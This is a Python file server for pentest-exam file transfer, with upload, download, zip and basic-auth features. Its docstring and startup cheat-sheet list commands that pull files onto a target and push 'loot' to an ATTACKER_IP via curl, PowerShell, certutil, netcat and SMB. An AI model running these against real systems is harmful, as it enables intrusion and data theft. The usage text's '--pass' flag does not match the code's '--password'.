#!/usr/bin/env python3
"""
fileserver.py - a hardened, zero-dependency browser-based file server
for OSCP / pentest-exam file transfer scenarios. stdlib only, so it runs
on any box that already has Python 3 - no pip install, no internet needed.

WHY THIS EXISTS
  Classic "python3 -m http.server" only does downloads. Community upload
  variants (e.g. the TJ Null / bones7456 lineage) add uploads but parse
  multipart data with a fragile readline()-based loop, have no size caps,
  no auth option, and die loudly on a malformed request. This rewrite
  keeps the spirit (upload lands in whatever directory you're currently
  browsing, like the TJ Null version) but:
    - parses multipart bodies by exact byte length, not line-by-line
    - never lets one bad request take the whole server down
    - caps upload size so a huge/garbled POST can't exhaust memory
    - adds things that are actually useful mid-exam (see FEATURES)

FEATURES
  - Browse directories in a browser; download any file by clicking it
  - Upload lands in the directory you're currently browsing (cd-aware),
    exactly like clicking "upload" in a Windows Explorer / Nautilus window
  - Drag-and-drop multi-file upload, plus a dedicated /upload?dir=X
    endpoint and a raw-body mode for headless curl/PowerShell uploads
  - "View raw" link per file - read flag.txt / config files inline in
    the browser without downloading, forced to text/plain (no HTML/JS
    execution risk even if the file is .html)
  - "Download folder as .zip" link on every directory
  - Optional HTTP Basic Auth (--user/--pass) so you don't bare this to
    the whole exam VPN by accident
  - Upload size cap (--max-mb, default 1024) -> clean 413, not a crash
  - Human-readable sizes, last-modified timestamps, breadcrumb nav
  - /__ping endpoint to sanity-check connectivity before trusting a
    transfer ("is the firewall even letting this through?")
  - Every request logged to stderr with a timestamp; --log FILE also
    appends a plain-text audit trail you can screenshot as evidence
  - A startup cheat-sheet of alternative transfer methods (impacket-smb,
    certutil, iwr, nc, scp) for when HTTP itself is blocked

USAGE
  python3 fileserver.py                       # serve ./  on 0.0.0.0:8000
  python3 fileserver.py -d /tmp/loot -p 80
  python3 fileserver.py --user bob --pass hunter2   # require basic auth
  python3 fileserver.py --max-mb 200 --log transfer.log

ON THE TARGET
  Windows (PowerShell) : iwr http://ATTACKER_IP:8000/FILE -OutFile FILE
  Windows (certutil)   : certutil -urlcache -split -f http://ATTACKER_IP:8000/FILE FILE
  Linux                : wget http://ATTACKER_IP:8000/FILE
  Upload (browser)     : open http://ATTACKER_IP:8000/ and use the form
  Upload (curl)        : curl -F "file=@loot.txt" http://ATTACKER_IP:8000/upload
  Upload (PowerShell)  : Invoke-WebRequest -Uri http://ATTACKER_IP:8000/upload -Method Post -InFile loot.txt
"""

import argparse
import base64
import datetime
import html
import io
import os
import socket
import sys
import threading
import time
import urllib.parse
import zipfile
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

# ----------------------------------------------------------------------
# Templates
# ----------------------------------------------------------------------

PAGE_HEAD = """<!DOCTYPE html>
<html><head><meta charset="utf-8">
<title>fileserver</title>
<style>
  :root { color-scheme: dark; }
  body { font-family: ui-monospace, Consolas, monospace; background:#111; color:#ddd; margin:2em; }
  a { color:#7fd4ff; text-decoration:none; }
  a:hover { text-decoration:underline; }
  table { border-collapse: collapse; width:100%; }
  td,th { padding:4px 10px; text-align:left; border-bottom:1px solid #333; }
  th { color:#888; font-weight:normal; font-size:0.85em; text-transform:uppercase; }
  tr.dir td:first-child::before { content: "[D] "; color:#9f9; }
  .size, .mtime { color:#999; font-size:0.9em; white-space:nowrap; }
  .actions a { margin-right:10px; font-size:0.85em; color:#888; }
  .actions a:hover { color:#7fd4ff; }
  .crumbs { margin-bottom:1em; color:#888; }
  .crumbs a { color:#7fd4ff; }
  .topbar { display:flex; justify-content:space-between; align-items:baseline; flex-wrap:wrap; gap:1em; }
  .topbar .tools a { margin-left:14px; font-size:0.85em; }
  form.upload { margin-top:2em; padding:1em; border:1px dashed #555; border-radius:6px; }
  form.mkdir { margin-top:1em; display:flex; gap:8px; }
  form.mkdir input[type=text] { background:#1a1a1a; border:1px solid #444; color:#ddd; padding:6px; border-radius:4px; }
  input[type=submit], button { background:#2a6; color:#fff; border:0; padding:6px 14px; cursor:pointer; border-radius:4px; }
  .drop { border:2px dashed #555; padding:2em; text-align:center; margin-bottom:1em; border-radius:6px; }
  .drop.hover { border-color:#7fd4ff; }
  .msg { padding:10px; border-radius:6px; margin-bottom:1em; }
  .msg.ok { background:#163; }
  .msg.err { background:#622; }
  .empty { color:#666; font-style:italic; padding:1em 0; }
  footer { margin-top:2em; color:#555; font-size:0.8em; }
</style></head><body>
"""

PAGE_FORM = """
<form class="upload" method="POST" action="{upload_action}" enctype="multipart/form-data" id="f">
  <div class="drop" id="drop">Drag files here, or choose below (uploads land in <code>{cwd}</code>)</div>
  <input type="file" name="file" multiple>
  <input type="submit" value="Upload">
</form>
<form class="mkdir" method="POST" action="{mkdir_action}">
  <input type="text" name="name" placeholder="new folder name" required>
  <button type="submit">New folder</button>
</form>
<script>
  const drop = document.getElementById('drop');
  ['dragover','dragenter'].forEach(ev => drop.addEventListener(ev, e => {{
    e.preventDefault(); drop.classList.add('hover');
  }}));
  ['dragleave','drop'].forEach(ev => drop.addEventListener(ev, e => {{
    e.preventDefault(); drop.classList.remove('hover');
  }}));
  drop.addEventListener('drop', e => {{
    const dt = new DataTransfer();
    for (const f of e.dataTransfer.files) dt.items.add(f);
    document.querySelector('input[type=file]').files = dt.files;
  }});
</script>
<footer>fileserver - stdlib-only pentest file transfer helper</footer>
</body></html>
"""

TEXT_VIEW_EXTS = {
    ".txt", ".log", ".md", ".cfg", ".conf", ".ini", ".json", ".xml", ".yml",
    ".yaml", ".py", ".ps1", ".psm1", ".bat", ".cmd", ".sh", ".c", ".h", ".cpp",
    ".js", ".html", ".htm", ".css", ".csv", ".sql", ".java", ".php", ".rb",
    ".go", ".rs", ".toml", ".env",
}

MAX_LISTING_ENTRIES = 5000  # sanity cap so a giant directory can't hang rendering


def human_size(n):
    for unit in ("B", "KB", "MB", "GB", "TB"):
        if n < 1024 or unit == "TB":
            return f"{n:.0f}{unit}" if unit == "B" else f"{n:.1f}{unit}"
        n /= 1024


def human_time(ts):
    try:
        return datetime.datetime.fromtimestamp(ts).strftime("%Y-%m-%d %H:%M")
    except (OSError, OverflowError, ValueError):
        return "-"


# ----------------------------------------------------------------------
# Request handler
# ----------------------------------------------------------------------

class Handler(BaseHTTPRequestHandler):
    server_version = "fileserver/2.0"
    protocol_version = "HTTP/1.1"  # keep-alive; big speedup for many small files

    # class-level config, set by main() before the server starts
    root = "."
    max_upload_bytes = 1024 * 1024 * 1024
    auth_header = None          # precomputed "Basic base64(user:pass)" or None
    log_lock = threading.Lock()
    log_file = None

    # ---------------- helpers ----------------

    def _safe_join(self, rel_path):
        """Resolve a URL-decoded relative path to an absolute path confined
        to self.root. Returns None if it would escape root."""
        rel_path = rel_path.lstrip("/")
        candidate = os.path.normpath(os.path.join(self.root, rel_path))
        root_abs = os.path.abspath(self.root)
        candidate_abs = os.path.abspath(candidate)
        if candidate_abs == root_abs or candidate_abs.startswith(root_abs + os.sep):
            return candidate_abs
        return None

    def _url_rel_dir(self):
        """The directory part of the current request path, decoded, no query."""
        p = urllib.parse.urlparse(self.path).path
        p = urllib.parse.unquote(p)
        return p

    def _check_auth(self):
        if self.auth_header is None:
            return True
        got = self.headers.get("Authorization", "")
        if got == self.auth_header:
            return True
        self.send_response(401)
        self.send_header("WWW-Authenticate", 'Basic realm="fileserver"')
        self.send_header("Content-Length", "0")
        self.end_headers()
        return False

    def log_message(self, fmt, *args):
        line = "[%s] %s - %s" % (
            datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            self.address_string(),
            fmt % args,
        )
        sys.stderr.write(line + "\n")
        if self.log_file:
            with self.log_lock:
                try:
                    with open(self.log_file, "a", encoding="utf-8") as f:
                        f.write(line + "\n")
                except OSError:
                    pass  # never let logging failures break a transfer

    def _html_error(self, code, msg):
        try:
            self.send_error(code, msg)
        except (BrokenPipeError, ConnectionResetError, ConnectionAbortedError):
            pass

    # ---------------- GET ----------------

    def do_GET(self):
        try:
            if not self._check_auth():
                return
            parsed = urllib.parse.urlparse(self.path)
            url_path = urllib.parse.unquote(parsed.path)
            qs = urllib.parse.parse_qs(parsed.query)

            if url_path == "/__ping":
                self._reply_text(200, "pong\n")
                return

            if url_path in ("/favicon.ico",):
                self.send_response(204)
                self.send_header("Content-Length", "0")
                self.end_headers()
                return

            full = self._safe_join(url_path)
            if full is None:
                self._html_error(403, "Path escapes served root")
                return

            if os.path.isdir(full):
                if "zip" in qs:
                    self._send_zip(full)
                else:
                    msg = qs.get("msg", [None])[0]
                    ok = qs.get("ok", ["1"])[0] == "1"
                    self._list_dir(full, url_path, msg=msg, ok=ok)
                return

            if os.path.isfile(full):
                inline = "raw" in qs
                self._send_file(full, inline)
                return

            self._html_error(404, "Not found")
        except (BrokenPipeError, ConnectionResetError, ConnectionAbortedError):
            pass  # client hung up mid-transfer; not our problem
        except Exception as e:  # noqa: BLE001 - last-resort guard, server must survive
            self.log_message("unhandled error in GET %s: %r", self.path, e)
            self._html_error(500, "Internal error")

    def _list_dir(self, full, url_path, msg=None, ok=True):
        root_abs = os.path.abspath(self.root)
        rel = os.path.relpath(full, root_abs)
        rel = "" if rel == "." else rel.replace(os.sep, "/")

        try:
            names = os.listdir(full)
        except OSError as e:
            self._html_error(404, f"Cannot list directory: {e}")
            return

        dirs, files = [], []
        for name in sorted(names, key=str.lower):
            p = os.path.join(full, name)
            try:
                st = os.stat(p)
            except OSError:
                continue
            if os.path.isdir(p):
                dirs.append((name, st))
            else:
                files.append((name, st))
        entries = dirs + files
        truncated = len(entries) > MAX_LISTING_ENTRIES
        entries = entries[:MAX_LISTING_ENTRIES]

        # breadcrumbs
        crumbs = ['<a href="/">root</a>']
        acc = ""
        if rel:
            for part in rel.split("/"):
                acc = acc + "/" + part if acc else part
                crumbs.append(f'<a href="/{urllib.parse.quote(acc)}/">{html.escape(part)}</a>')
        crumb_html = " / ".join(crumbs)

        rows = []
        if rel:
            parent = os.path.dirname(rel)
            rows.append(
                '<tr class="dir"><td><a href="/%s">..</a></td><td></td><td></td><td></td></tr>'
                % urllib.parse.quote(parent)
            )
        for name, st in entries:
            href = urllib.parse.quote((rel + "/" + name) if rel else name)
            is_dir = os.path.isdir(os.path.join(full, name))
            mtime = human_time(st.st_mtime)
            if is_dir:
                rows.append(
                    '<tr class="dir"><td><a href="/%s/">%s/</a></td><td></td><td class="mtime">%s</td>'
                    '<td class="actions"><a href="/%s/?zip=1">zip</a></td></tr>'
                    % (href, html.escape(name), mtime, href)
                )
            else:
                size = human_size(st.st_size)
                ext = os.path.splitext(name)[1].lower()
                actions = f'<a href="/{href}">download</a>'
                if ext in TEXT_VIEW_EXTS and st.st_size < 5 * 1024 * 1024:
                    actions += f' <a href="/{href}?raw=1">view</a>'
                rows.append(
                    '<tr><td><a href="/%s">%s</a></td><td class="size">%s</td>'
                    '<td class="mtime">%s</td><td class="actions">%s</td></tr>'
                    % (href, html.escape(name), size, mtime, actions)
                )

        table = (
            '<table><tr><th>name</th><th>size</th><th>modified</th><th></th></tr>'
            + "".join(rows)
            + "</table>"
        )
        if not entries:
            table = '<div class="empty">(empty directory)</div>'
        if truncated:
            table += f'<p class="empty">... listing truncated at {MAX_LISTING_ENTRIES} entries</p>'

        upload_action = "/" + urllib.parse.quote(rel) if rel else "/"
        upload_action = upload_action.rstrip("/") + "/upload" if rel else "/upload"
        mkdir_action = ("/" + urllib.parse.quote(rel)).rstrip("/") + "/mkdir" if rel else "/mkdir"

        body = PAGE_HEAD
        if msg:
            cls = "ok" if ok else "err"
            body += '<div class="msg %s">%s</div>' % (cls, html.escape(msg))
        body += (
            '<div class="topbar"><div class="crumbs">%s</div>'
            '<div class="tools"><a href="?zip=1">download this folder as .zip</a></div></div>'
            % crumb_html
        )
        body += table
        body += PAGE_FORM.format(
            upload_action=upload_action,
            mkdir_action=mkdir_action,
            cwd=html.escape("/" + rel if rel else "/"),
        )
        data = body.encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def _send_file(self, full, inline):
        try:
            size = os.path.getsize(full)
            f = open(full, "rb")
        except OSError:
            self._html_error(404, "Not found")
            return
        disposition = "inline" if inline else "attachment"
        content_type = "text/plain; charset=utf-8" if inline else "application/octet-stream"
        self.send_response(200)
        self.send_header("Content-Type", content_type)
        self.send_header(
            "Content-Disposition",
            '%s; filename="%s"' % (disposition, os.path.basename(full).replace('"', "")),
        )
        self.send_header("Content-Length", str(size))
        self.end_headers()
        try:
            with f:
                while True:
                    chunk = f.read(65536)
                    if not chunk:
                        break
                    self.wfile.write(chunk)
        except (BrokenPipeError, ConnectionResetError, ConnectionAbortedError):
            pass

    def _send_zip(self, full):
        buf = io.BytesIO()
        base = os.path.basename(full.rstrip(os.sep)) or "root"
        try:
            with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
                for dirpath, _dirnames, filenames in os.walk(full):
                    for fn in filenames:
                        fp = os.path.join(dirpath, fn)
                        arcname = os.path.join(base, os.path.relpath(fp, full))
                        try:
                            zf.write(fp, arcname)
                        except OSError:
                            continue
        except Exception as e:  # noqa: BLE001
            self.log_message("zip build failed: %r", e)
            self._html_error(500, "Could not build zip")
            return
        data = buf.getvalue()
        self.send_response(200)
        self.send_header("Content-Type", "application/zip")
        self.send_header("Content-Disposition", f'attachment; filename="{base}.zip"')
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        try:
            self.wfile.write(data)
        except (BrokenPipeError, ConnectionResetError, ConnectionAbortedError):
            pass

    def _reply_text(self, code, text):
        data = text.encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", "text/plain; charset=utf-8")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    # ---------------- POST (upload / mkdir) ----------------

    def do_POST(self):
        try:
            if not self._check_auth():
                return
            parsed = urllib.parse.urlparse(self.path)
            url_path = urllib.parse.unquote(parsed.path)
            qs = urllib.parse.parse_qs(parsed.query)

            if url_path.rstrip("/").endswith("/mkdir") or url_path == "/mkdir":
                self._handle_mkdir(url_path, qs)
                return

            if url_path.rstrip("/").endswith("/upload") or url_path == "/upload":
                self._handle_upload(url_path, qs)
                return

            self._html_error(404, "Not found")
        except (BrokenPipeError, ConnectionResetError, ConnectionAbortedError):
            pass
        except Exception as e:  # noqa: BLE001
            self.log_message("unhandled error in POST %s: %r", self.path, e)
            self._html_error(500, "Internal error")

    def _target_dir_from_upload_path(self, url_path, qs):
        """Figure out which server-side directory an /upload or /mkdir
        request should act on: ?dir=... wins, else the path prefix before
        /upload or /mkdir (so uploading while 'browsing' a subfolder lands
        there, matching the classic Explorer-style workflow)."""
        if "dir" in qs:
            target = self._safe_join(qs["dir"][0])
            return target
        prefix = url_path
        for suffix in ("/upload", "/mkdir"):
            if prefix.endswith(suffix):
                prefix = prefix[: -len(suffix)]
                break
        if prefix in ("", "/"):
            return os.path.abspath(self.root)
        return self._safe_join(prefix)

    def _drain(self, length):
        """Always read exactly `length` bytes off the socket so the
        connection stays in a valid state, even on an error path."""
        remaining = length
        while remaining > 0:
            chunk = self.rfile.read(min(remaining, 65536))
            if not chunk:
                break
            remaining -= len(chunk)

    def _handle_mkdir(self, url_path, qs):
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length) if length else b""
        params = urllib.parse.parse_qs(body.decode("utf-8", errors="replace"))
        name = params.get("name", [""])[0].strip()
        target_dir = self._target_dir_from_upload_path(url_path, qs)

        if target_dir is None:
            self._html_error(403, "Path escapes served root")
            return
        name = os.path.basename(name.replace("\\", "/"))
        if not name or name in (".", ".."):
            self._redirect_back(target_dir, "Invalid folder name", ok=False)
            return
        try:
            os.makedirs(os.path.join(target_dir, name), exist_ok=True)
        except OSError as e:
            self._redirect_back(target_dir, f"Could not create folder: {e}", ok=False)
            return
        self._redirect_back(target_dir, f"Created folder '{name}'", ok=True)

    def _handle_upload(self, url_path, qs):
        length = int(self.headers.get("Content-Length", 0))
        content_type = self.headers.get("Content-Type", "")

        if length == 0:
            self._html_error(400, "No content")
            return

        if length > self.max_upload_bytes:
            self._drain(length)
            self._html_error(413, f"Upload exceeds limit ({human_size(self.max_upload_bytes)})")
            return

        target_dir = self._target_dir_from_upload_path(url_path, qs)
        if target_dir is None:
            self._drain(length)
            self._html_error(403, "Path escapes served root")
            return

        if "multipart/form-data" in content_type:
            boundary = None
            for piece in content_type.split(";"):
                piece = piece.strip()
                if piece.startswith("boundary="):
                    boundary = piece[len("boundary="):].strip('"').encode()
                    break
            if not boundary:
                self._drain(length)
                self._html_error(400, "Missing multipart boundary")
                return
            data = self.rfile.read(length)
            try:
                saved = self._save_multipart(data, boundary, target_dir)
            except Exception as e:  # noqa: BLE001
                self.log_message("multipart parse failed: %r", e)
                saved = []
        else:
            qsname = qs.get("name", ["upload.bin"])[0]
            fname = os.path.basename(qsname.replace("\\", "/")) or "upload.bin"
            dest = os.path.join(target_dir, fname)
            with open(dest, "wb") as out:
                remaining = length
                while remaining > 0:
                    chunk = self.rfile.read(min(remaining, 65536))
                    if not chunk:
                        break
                    out.write(chunk)
                    remaining -= len(chunk)
            saved = [fname]

        if self.headers.get("X-Requested-With") == "fetch" or "application/json" in self.headers.get("Accept", ""):
            msg = ("Uploaded: " + ", ".join(saved)) if saved else "No files found in upload"
            self._reply_text(200 if saved else 400, msg + "\n")
            return

        self._redirect_back(
            target_dir,
            ("Uploaded: " + ", ".join(saved)) if saved else "No files found in upload (check field name is 'file')",
            ok=bool(saved),
        )

    def _save_multipart(self, data, boundary, target_dir):
        saved = []
        marker = b"--" + boundary
        parts = data.split(marker)
        for part in parts:
            if b"Content-Disposition" not in part:
                continue
            header_end = part.find(b"\r\n\r\n")
            if header_end == -1:
                continue
            header = part[:header_end].decode("utf-8", errors="replace")
            body = part[header_end + 4:]
            if body.endswith(b"\r\n"):
                body = body[:-2]
            if 'filename="' not in header:
                continue  # a plain form field, not a file part
            fname = header.split('filename="', 1)[1].split('"', 1)[0]
            if not fname:
                continue
            fname = os.path.basename(fname.replace("\\", "/"))
            if not fname or fname in (".", ".."):
                continue
            dest = os.path.join(target_dir, fname)
            with open(dest, "wb") as out:
                out.write(body)
            saved.append(fname)
        return saved

    def _redirect_back(self, target_dir, message, ok=True):
        rel = os.path.relpath(target_dir, os.path.abspath(self.root))
        rel = "" if rel == "." else rel.replace(os.sep, "/")
        location = "/" + urllib.parse.quote(rel)
        if not location.endswith("/"):
            location += "/"
        location += "?msg=" + urllib.parse.quote(message) + ("&ok=1" if ok else "&ok=0")
        self.send_response(303)
        self.send_header("Location", location)
        self.send_header("Content-Length", "0")
        self.end_headers()


def get_default_route_ip():
    """What the OS would use to reach the internet - usually eth0/Wi-Fi,
    almost never a VPN tunnel like tun0, since VPN routes are typically
    scoped to a lab subnet rather than being the default route."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        return s.getsockname()[0]
    except OSError:
        return None
    finally:
        s.close()


def list_interface_ips():
    """Best-effort listing of {iface_name: ipv4} for every interface,
    tun/tap/wg (VPN) included. Tries the Linux ioctl route first (no
    subprocess needed), falls back to parsing `ip addr`, then `ifconfig`,
    then just the default-route trick. Never raises - worst case returns
    an empty dict and the caller falls back to 0.0.0.0 wording."""
    ips = {}

    # --- attempt 1: Linux SIOCGIFADDR ioctl, no external process needed ---
    try:
        import fcntl
        import struct

        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        for _idx, name in socket.if_nameindex():
            try:
                packed = struct.pack("256s", name[:15].encode())
                addr = fcntl.ioctl(s.fileno(), 0x8915, packed)  # SIOCGIFADDR
                ips[name] = socket.inet_ntoa(addr[20:24])
            except OSError:
                continue  # interface has no IPv4 address (common, not an error)
        s.close()
        if ips:
            return ips
    except ImportError:
        pass  # not on Linux/Unix (fcntl unavailable, e.g. Windows) - fall through

    # --- attempt 2: parse `ip -4 -o addr show` (most Linux systems) ---
    try:
        import subprocess
        out = subprocess.run(
            ["ip", "-4", "-o", "addr", "show"], capture_output=True, text=True, timeout=2
        )
        for line in out.stdout.splitlines():
            parts = line.split()
            if len(parts) >= 4:
                name = parts[1]
                addr = parts[3].split("/")[0]
                ips[name] = addr
        if ips:
            return ips
    except Exception:
        pass

    # --- attempt 3: parse `ifconfig` (older Linux / macOS / BSD) ---
    try:
        import subprocess
        out = subprocess.run(["ifconfig"], capture_output=True, text=True, timeout=2)
        name = None
        for line in out.stdout.splitlines():
            if line and not line[0].isspace():
                name = line.split(":")[0].split()[0]
            elif name and ("inet " in line or "inet addr:" in line):
                for token in line.replace("addr:", "").split():
                    if token.count(".") == 3 and token[0].isdigit():
                        ips[name] = token
                        break
        if ips:
            return ips
    except Exception:
        pass

    # --- last resort: whatever the default route reveals ---
    fallback = get_default_route_ip()
    if fallback:
        ips["default"] = fallback
    return ips


VPN_NAME_HINTS = ("tun", "tap", "wg", "ppp", "utun")


def choose_display_ip(explicit_bind, iface_arg, interfaces):
    """Decide which IP to print in the cheat-sheet. Priority:
    1. an explicit non-wildcard --bind address
    2. a user-forced --iface name
    3. the first interface whose name looks VPN-like (tun0, wg0, ...)
    4. the default-route IP (eth0/Wi-Fi) as a last guess
    """
    if explicit_bind not in ("0.0.0.0", "::", ""):
        return explicit_bind, "bind address you gave"
    if iface_arg and iface_arg in interfaces:
        return interfaces[iface_arg], f"--iface {iface_arg}"
    for name, ip in interfaces.items():
        if any(name.startswith(h) for h in VPN_NAME_HINTS) and ip != "127.0.0.1":
            return ip, f"auto-detected VPN-looking interface '{name}'"
    non_loopback = {n: i for n, i in interfaces.items() if i != "127.0.0.1"}
    if non_loopback:
        name, ip = next(iter(non_loopback.items()))
        return ip, f"guessed from interface '{name}' (not VPN-tagged - verify this is right!)"
    return "127.0.0.1", "no interfaces detected, defaulting to loopback"


def print_cheatsheet(ip, port, auth, interfaces=None, reason="", wildcard_bind=True):
    auth_note = "  (Basic Auth required)" if auth else ""
    print("=" * 72)
    if interfaces:
        print("Detected interfaces:")
        for name, addr in interfaces.items():
            tag = "  <- VPN tunnel? use this on labs/exam" if any(
                name.startswith(h) for h in VPN_NAME_HINTS
            ) else ""
            print(f"  {name:10s} {addr}{tag}")
        print(f"\nUsing {ip} below ({reason}).")
        if wildcard_bind:
            print("Server listens on ALL interfaces (bound to 0.0.0.0) - if that's")
            print("the wrong IP for your target, just substitute the right one")
            print("from the list above in the commands below.")
        else:
            print(f"Server is bound ONLY to {ip} - it will NOT be reachable on the")
            print("other interfaces listed above, even though they're shown.")
        print("-" * 72)
    print(f"Serving at http://{ip}:{port}/{auth_note}")
    print("=" * 72)
    print(f"""
Download TO target:
  Windows (PowerShell) : iwr http://{ip}:{port}/FILE -OutFile FILE
  Windows (certutil)   : certutil -urlcache -split -f http://{ip}:{port}/FILE FILE
  Linux (wget)         : wget http://{ip}:{port}/FILE
  Linux (curl)         : curl -O http://{ip}:{port}/FILE

Upload FROM target to this server:
  Browser              : open http://{ip}:{port}/  -> drag files onto the page
  curl (multipart)     : curl -F "file=@loot.txt" http://{ip}:{port}/upload
  curl (raw body)      : curl --data-binary @loot.txt "http://{ip}:{port}/upload?name=loot.txt"
  PowerShell           : Invoke-WebRequest -Uri http://{ip}:{port}/upload -Method Post -InFile loot.txt
  Upload into a subdir : add ?dir=path/to/folder to the /upload URL

Quick extras:
  Connectivity check   : curl http://{ip}:{port}/__ping        -> should print "pong"
  View a file inline   : http://{ip}:{port}/FILE?raw=1          (no download prompt)
  Zip a whole folder   : http://{ip}:{port}/PATH/?zip=1

Other transfer methods worth having on hand if HTTP is blocked:
  SMB share (Impacket) : impacket-smbserver share $(pwd) -smb2support
                          then on Windows: copy \\\\{ip}\\share\\FILE  .
  Plain HTTP (no upl.) : python3 -m http.server {port}
  Netcat file send     : nc -lvnp 4444 > out.file         (receiver)
                          nc {ip} 4444 < out.file           (sender)
  SCP (if SSH present) : scp FILE user@{ip}:/path/
""")
    print("=" * 72)


def main():
    ap = argparse.ArgumentParser(description="Hardened browser-based file upload/download server for pentest work")
    ap.add_argument("-d", "--dir", default=".", help="Directory to serve (default: current dir)")
    ap.add_argument("-p", "--port", type=int, default=8000, help="Port (default: 8000)")
    ap.add_argument("-b", "--bind", default="0.0.0.0", help="Bind address (default: 0.0.0.0, i.e. all interfaces)")
    ap.add_argument(
        "--iface",
        default=None,
        help="Interface name to display in the cheat-sheet (e.g. tun0). "
             "Doesn't change what the server listens on - it already listens "
             "on every interface by default - just which IP gets printed.",
    )
    ap.add_argument("--user", default=None, help="Enable HTTP Basic Auth: username")
    ap.add_argument("--password", default=None, help="Enable HTTP Basic Auth: password")
    ap.add_argument("--max-mb", type=int, default=1024, help="Max upload size in MB (default: 1024)")
    ap.add_argument("--log", default=None, help="Append a plain-text request log to this file")
    args = ap.parse_args()

    if not os.path.isdir(args.dir):
        print(f"error: {args.dir} is not a directory", file=sys.stderr)
        sys.exit(1)

    if bool(args.user) != bool(args.password):
        print("error: --user and --password must be given together", file=sys.stderr)
        sys.exit(1)

    Handler.root = os.path.abspath(args.dir)
    Handler.max_upload_bytes = args.max_mb * 1024 * 1024
    Handler.log_file = args.log
    if args.user:
        token = base64.b64encode(f"{args.user}:{args.password}".encode()).decode()
        Handler.auth_header = "Basic " + token

    interfaces = list_interface_ips()
    ip, reason = choose_display_ip(args.bind, args.iface, interfaces)
    wildcard_bind = args.bind in ("0.0.0.0", "::", "")
    print_cheatsheet(
        ip, args.port, bool(args.user), interfaces=interfaces, reason=reason, wildcard_bind=wildcard_bind
    )

    try:
        httpd = ThreadingHTTPServer((args.bind, args.port), Handler)
    except OSError as e:
        print(f"error: could not bind {args.bind}:{args.port}: {e}", file=sys.stderr)
        sys.exit(1)

    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        print("\nShutting down.")
    finally:
        httpd.server_close()


if __name__ == "__main__":
    main()
